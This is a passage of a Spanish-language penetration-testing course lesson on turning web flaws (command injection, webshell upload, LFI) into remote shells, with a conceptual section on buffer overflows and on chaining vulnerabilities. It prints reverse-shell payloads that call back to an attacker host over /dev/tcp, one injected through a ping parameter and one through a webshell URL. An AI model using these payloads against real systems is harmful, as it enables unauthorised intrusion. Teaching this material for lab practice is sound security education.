# 🌐 De vulnerabilidad web a RCE manual

<img src="../0-assets/04-web-rce.svg" alt="De web a RCE" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Convertir vulnerabilidades web en ejecución de comandos
- Encadenar fallos hasta una shell
- Entender a grandes rasgos los desbordamientos de búfer
- Cerrar el bloque de explotación

---

## 📚 De la web a la shell

Las vulnerabilidades web (semanas 08-09) a menudo llevan a **RCE** (ejecución remota de comandos) y de ahí a una **shell** del sistema. Caminos habituales:

### Inyección de comandos

Un parámetro que acaba en una llamada al sistema:

```
ping?host=8.8.8.8; bash -i >& /dev/tcp/192.168.56.1/4444 0>&1
```

El `;` encadena tu comando. Variantes: `|`, `&&`, `$(...)`, backticks.

### Carga de webshell (semana 09)

Subes `shell.php` y la invocas:

```
http://objetivo/uploads/shell.php?cmd=bash+-i+>%26+/dev/tcp/IP/4444+0>%261
```

### LFI a RCE

Incluir un log envenenado, `php://filter`, o un archivo de sesión con código PHP.

> 💡 El patrón común: logras **ejecutar un comando** → lanzas una **reverse shell** → la estabilizas (teoría 02) → continúas.

---

## 🧱 Desbordamientos de búfer: la idea

Los **desbordamientos de búfer** (*buffer overflow*) son una clase clásica de vulnerabilidad de **corrupción de memoria**. La idea, a grandes rasgos:

- Un programa reserva un espacio fijo (búfer) para unos datos.
- Si no comprueba el tamaño, una entrada **más larga** sobrescribe memoria contigua.
- Controlando qué se sobrescribe, un atacante puede **desviar la ejecución** del programa.

Las defensas modernas (ASLR, DEP/NX, *stack canaries*, PIE) dificultan mucho su explotación, y escribir estos exploits es un campo especializado. En este bootcamp te quedas en la **comprensión conceptual** y en **usar** PoC públicos ya escritos contra laboratorios diseñados para ello; la construcción de exploits de memoria desde cero es materia de cursos dedicados de *exploit development*.

> 📚 Para profundizar de forma legal y guiada: salas de TryHackMe/HackTheBox de *binary exploitation* y los laboratorios de desarrollo de exploits de OffSec.

---

## 🔗 Encadenar vulnerabilidades

Un compromiso real rara vez es un solo fallo. Ejemplo de **cadena**:

```
LFI (lee config) → credenciales de BD → login en panel admin →
carga de archivo → webshell → reverse shell → (escalada, semana 16)
```

Pensar en cadenas es lo que distingue a un pentester de un escáner.

---

## 🏁 Cierre del bloque de explotación

```
12 Análisis de vulnerabilidades → qué explotar
13 Metasploit                   → explotar con framework
14 Explotación manual           → explotar sin framework, entendiendo
──────────────────────────────────────────────
15 Ataques a credenciales       → el siguiente paso
16-17 Escalada de privilegios   → de usuario a root/admin
20 Post-explotación             → persistencia y pivoting
```

---

## ✅ Comprueba que entendiste

1. ¿Cómo conviertes una inyección de comandos en una shell?
2. En una frase, ¿qué es un desbordamiento de búfer?
3. ¿Qué significa «encadenar vulnerabilidades» y por qué importa?

[← Adaptar exploits](03-adaptar-exploits.md) · [Ejercicios →](../2-ejercicios/01-shells-netcat.md)